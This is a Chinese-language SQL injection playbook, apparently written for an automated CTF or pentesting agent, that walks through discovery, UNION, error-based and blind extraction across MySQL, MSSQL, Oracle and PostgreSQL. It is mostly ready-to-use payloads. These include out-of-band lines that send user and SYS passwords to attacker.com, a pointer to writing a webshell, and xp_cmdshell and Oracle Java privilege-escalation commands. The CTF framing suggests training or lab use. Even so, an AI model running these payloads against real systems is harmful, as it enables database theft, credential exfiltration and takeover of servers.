---
title: "SQL Injection Testing & Exploitation Playbook"
domain: web
tags: [sqli, sql-injection, sql, union, blind, error-based, sqlmap, mysql, postgres, mssql, sqlite, SQL注入, 注入, 盲注]
summary: "Structured SQL injection methodology covering discovery, UNION/error/blind extraction, multi-DB payloads, and WAF bypass."
---

# SQL 注入完整方法论
> 融合来源：wgpsec/AboutSecurity（方法论主体）+ yaklang/hack-skills（多数据库攻击手册，见文末附录）。重复段已去重。
> 配套：（真实 CVE / INSERT-UPDATE / ThinkPHP / Django 场景）、（sqlmap tamper 链与高级用法）。
> 相关主题：nosql-injection.md、[ssrf.md](web/ssrf.md)、（Java Jackson WAF 绕过）。
>
> 本文件自包含：UNION/报错深度（REF: union-and-error）、盲注自动化（REF: blind-injection）、二次/堆叠/SQLite/INTO OUTFILE（REF: advanced-injection）、MSSQL/Oracle/PostgreSQL/Access 特定技术（REF: db-specific-injection）、WAF 绕过与 sqlmap（REF: waf-bypass-sqlmap）全部内联，无需外部子文件。

---

## Phase 0: POST 参数完整性（最先执行！）

1. analyze_response 提取**所有** input/button 的 name（含 hidden、submit）
2. **必须包含 submit 按钮** — PHP 用 `isset($_POST['submit'])` 做验证
3. 异常: 注入 `'` 和正常值响应相同 → 缺参数，立即检查

## Phase 1: 注入点发现 + 列数确认

1. 单引号 `'` 测试 → 有报错即存在注入
2. **ORDER BY 二分法**确定精确列数（⛔ 禁止从 1 逐个递增）:
   ```
   ORDER BY 10 → 错误 → ORDER BY 5 → 成功 → ORDER BY 8 → 错误
   → ORDER BY 6 → 成功 → ORDER BY 7 → 错误 → 列数 = 6
   ```
   ⛔ **ORDER BY N 成功 ≠ 列数是 N！必须找到 N+1 失败的边界才能确认**

## Phase 2: UNION 注入（首选！必须穷尽 6 种变体后才能放弃）

UNION 无截断限制，一次拿完整 flag。**必须按以下顺序尝试所有 6 种变体**:

```sql
-- ① 标准 UNION（让原查询空）
' AND 1=2 UNION SELECT 1,2,3,4,5,6-- 
-- ② NULL 代替数字
' AND 1=2 UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL-- 
-- ③ 不同注释符
' AND 1=2 UNION SELECT 1,2,3,4,5,6#
' AND 1=2 UNION SELECT 1,2,3,4,5,6-- -
-- ④ 大小写/注释绕过
' AND 1=2 UNiON SeLeCT 1,2,3,4,5,6-- 
-- ⑤ 检查回显位: 响应中出现了哪个数字(2/3/4)？该位置放查询
' AND 1=2 UNION SELECT 1,database(),3,4,5,6-- 
-- ⑥ 检查完整 HTML 源码（不只是摘要），搜索数字 1-6 是否在隐藏元素中
```

**策略**：一旦某个变体成功找到回显位（响应中出现数字），立即用该变体提取数据，无需继续测试剩余变体。全部失败才转 Phase 3。

## Phase 3: 报错注入（UNION 失败后使用，截断陷阱！）

报错注入有多种方式，**按优先级尝试**（某种被过滤就换下一种）：

### 方式 1: EXTRACTVALUE（首选，MySQL 5.1+）
最多返回 32 字符：
```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,database()))-- 
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())))-- 
```

### 方式 2: UPDATEXML（EXTRACTVALUE 被过滤时）
```sql
' AND UPDATEXML(1,CONCAT(0x7e,database()),1)-- 
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())),1)-- 
```

### 方式 3: floor+rand（MySQL 经典，兼容性最好）
```sql
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(database(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- 
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT flag FROM flag LIMIT 0,1),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- 
```

### 方式 4: exp() 溢出（MySQL 5.5.5-5.5.49）
```sql
' AND exp(~(SELECT*FROM(SELECT database())a))-- 
```

### 方式 5: BIGINT 溢出
```sql
' AND !(SELECT*FROM(SELECT database())a)-~0-- 
```

**数据库差异**：
- MSSQL: `' AND 1=CONVERT(int,@@version)--` 或 `' AND 1=CAST(db_name() AS int)--`
- PostgreSQL: `' AND 1=CAST(version() AS int)--`

### ⛔⛔⛔ 提取 flag 值时：禁止手动 SUBSTRING 拼接！必须用脚本！

**触发条件**: EXTRACTVALUE 返回的 flag 被截断（< 预期长度）
**强制动作**: 
1. ⛔ **立即执行** 下文对应 REF 章节 获取 Python 自动提取脚本
2. 用 bash 执行该 Python 脚本（自动分段 + 拼接 + LENGTH 验证）
3. ⛔ 绝不手动写 SUBSTRING → 手动拼 hex 必丢字符 → 已连续 2 次导致任务失败

## 快速起步 — 首轮 payload 家族

| 场景 | 起手 | 原因 |
|---|---|---|
| 登录 / 布尔分支 | `' or 1=1--` | 认证/条件逻辑最快信号 |
| 数字型参数 | `1 or 1=1` | 不依赖引号闭合 |
| ORDER BY / 排序 | `1,2,3` 再 `1 desc--` | 结构探测 |
| 有可见报错 | `'` 后按库发探测 payload | 报错文本直接给出库类型 |
| 无回显 | 时间盲注 payload | 盲注稳定兜底 |
| 重过滤 / WAF | polyglot / 无空白变体 | 扩大解析器混淆面 |

稳定首轮集：

```text
'
' or 1=1--
' or '1'='1'--
1 or 1=1
') or ('1'='1
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
'||(SELECT pg_sleep(5))--
1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)
' order by 1--
' union select null--
```

按库路由：

| 线索 | 大概率 | 下一步 |
|---|---|---|
| `You have an error in your SQL syntax` | MySQL | `SLEEP()` + `@@version` |
| `Microsoft OLE DB Provider` | MSSQL | `WAITFOR DELAY` |
| `PG::` / `PostgreSQL` | PostgreSQL | `pg_sleep()` |
| `ORA-` 前缀 | Oracle | 转带外（OOB）或 XML 特性 |
| SQLite 报错、本地应用 | SQLite | 布尔/UNION + 文件行为 |

## 检测 — 行为差异信号

多数注入点靠**行为差异**而非报错发现：

| 信号 | 含义 |
|---|---|
| `'` 与 `''` 响应不同 | 字符串上下文注入点 |
| `1` vs `1-1` vs `2-1` 返回相同 | 算术被执行 |
| 条件里 `1=1` 与 `1=2` 改变结果 | 布尔注入 |
| ORDER BY N 枚举成功 | UNION 前置 |
| `'; WAITFOR DELAY '0:0:5'--` 延迟 | 时间盲注 |
| `'` 500、`''` 200 | 未处理异常 = SQLi |
| 响应长度差异 | 布尔盲注指标 |

**必须在所有参数类型里测**：URL query、POST body、JSON 字段、XML 值、HTTP 头（X-Forwarded-For / User-Agent / Referer / Cookie）。

## 数据库指纹

```sql
-- MySQL
VERSION()                  -- 版本串
@@datadir                  -- 数据目录
@@global.secure_file_priv  -- 文件读写限制

-- MSSQL
@@VERSION                  -- 含 "Microsoft SQL Server"
DB_NAME()                  -- 当前库
USER_NAME()                -- 当前用户

-- Oracle
SELECT banner FROM v$version WHERE ROWNUM=1
sys.database_name          -- 当前库
user                       -- 当前用户

-- PostgreSQL
version()
current_database()
current_user
```

## UNION 补充：列类型探测与跨库拼接

列数二分见上文 Phase 1 / REF: union-and-error。列类型用 NULL 最稳：

```sql
UNION SELECT NULL,NULL,NULL--
UNION SELECT 'a',NULL,NULL--   ← 定位字符串列
```

字符串列只收 int 时的跨库拼接：

```sql
-- MySQL
CONCAT(username,0x3a,password)
-- MSSQL
username+'|'+password
-- Oracle
username||'|'||password
-- PostgreSQL
username||':'||password
```

## 盲注 payload 速查

布尔盲注：

```sql
-- MySQL
' AND SUBSTRING(username,1,1)='a'--
' AND ASCII(SUBSTRING(username,1,1))>96--
-- Oracle
' AND SUBSTR((SELECT username FROM users WHERE rownum=1),1,1)='a'--
-- MSSQL
' AND SUBSTRING((SELECT TOP 1 username FROM users),1,1)='a'--
```

时间盲注：

```sql
-- MSSQL（最可靠）
'; IF (SUBSTRING(username,1,1)='a') WAITFOR DELAY '0:0:5'--
-- MySQL
' AND IF(SUBSTRING(username,1,1)='a',SLEEP(5),0)--
-- Oracle（无 SLEEP）
' AND 1=(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)--
' AND 1=UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual))--
-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

## 带外（OOB）补充

四大库 OOB 深度（xp_dirtree / UTL_HTTP 云元数据 / UTL_TCP / DBMS_LDAP / PG 带外）见上文 REF: db-specific-injection。此处仅补独有变体：

```sql
-- MSSQL OpenRowSet 回传（需 SQLOLEDB，出站 TCP；用 80/443 绕出站限制）
'; INSERT INTO OPENROWSET('SQLOLEDB',
  'DRIVER={SQL Server};SERVER=attacker.com,80;UID=sa;PWD=pass','SELECT * FROM foo')
  SELECT TOP 1 username+':'+password FROM users--

-- Oracle UTL_INADDR DNS 外带（常绕过 HTTP 限制）
'+UTL_INADDR.GET_HOST_NAME((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com')--
-- UTL_HTTP 支持代理 —— 可借企业代理出网

-- MySQL LOAD_FILE UNC（Windows + 出站 SMB 触发 DNS）
SELECT LOAD_FILE('\\\\attacker.com\\share')
```

INTO OUTFILE 写 Webshell 见上文 REF: advanced-injection（条件：FILE 权限、可写 web 根、`secure_file_priv=''`）。

## 提权到 OS

```sql
-- MSSQL xp_cmdshell 启用（需 sysadmin；用法见 REF db-specific-injection 1.1）
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--

-- MySQL UDF：写恶意 so 到文件系统后 CREATE FUNCTION ... SONAME

-- Oracle Java 存储过程
EXEC dbms_java.grant_permission('SCOTT','SYS:java.io.FilePermission','<<ALL FILES>>','execute');
```
